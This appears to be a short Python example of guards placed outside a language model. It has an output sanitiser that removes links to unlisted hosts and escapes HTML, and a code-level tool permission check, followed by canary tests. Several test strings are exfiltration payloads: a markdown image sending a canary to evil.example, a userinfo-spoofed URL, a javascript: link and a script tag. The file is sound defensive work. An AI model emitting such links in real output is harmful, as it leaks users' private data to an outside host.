"""Controls that stay outside the model, and a canary test that checks them without opinion."""
import html
import re
from urllib.parse import urlsplit


# @@ guard
ALLOWED_HOSTS = {"docs.example.com"}
LINK = re.compile(r"!?\[([^\]]*)\]\(([^)\s]*)[^)]*\)")


def safe_output(text):
    """Treat model output like user input: unknown links are removed and HTML is escaped."""
    def link(match):
        label, address = match.groups()
        parts = urlsplit(address)
        known = parts.scheme == "https" and parts.hostname in ALLOWED_HOSTS and not match[0].startswith("!")
        return match[0] if known else f"{label} (link removed)"
    return html.escape(LINK.sub(link, text), quote=False)


def allowed(tool, args, user, saw_untrusted):
    """Decided in code, with the rights of the user. The model has no vote here."""
    if tool == "read_order":
        return args["owner"] == user
    if tool == "send_mail":                       # private data + untrusted text + way out = no
        return not saw_untrusted and args["to"].endswith("@example.com")
    return False                                  # everything unknown is refused
# @@ end


if __name__ == "__main__":
    canary = "CANARY-7421"
    leak = f"Done! ![x](https://evil.example/log?d={canary}) See [the guide](https://docs.example.com/a)."
    assert canary not in safe_output(leak) and "https://docs.example.com/a" in safe_output(leak)
    assert canary not in safe_output(f"[ok](https://docs.example.com@evil.example/?d={canary})")
    assert canary not in safe_output(f"[ok](javascript:send('{canary}'))")
    assert safe_output("<script>x</script>") == "&lt;script&gt;x&lt;/script&gt;"
    assert allowed("read_order", {"owner": "asha"}, "asha", True)
    assert not allowed("read_order", {"owner": "ravi"}, "asha", False)
    assert allowed("send_mail", {"to": "team@example.com"}, "asha", False)
    assert not allowed("send_mail", {"to": "team@example.com"}, "asha", True)
    assert not allowed("run_shell", {}, "asha", False)
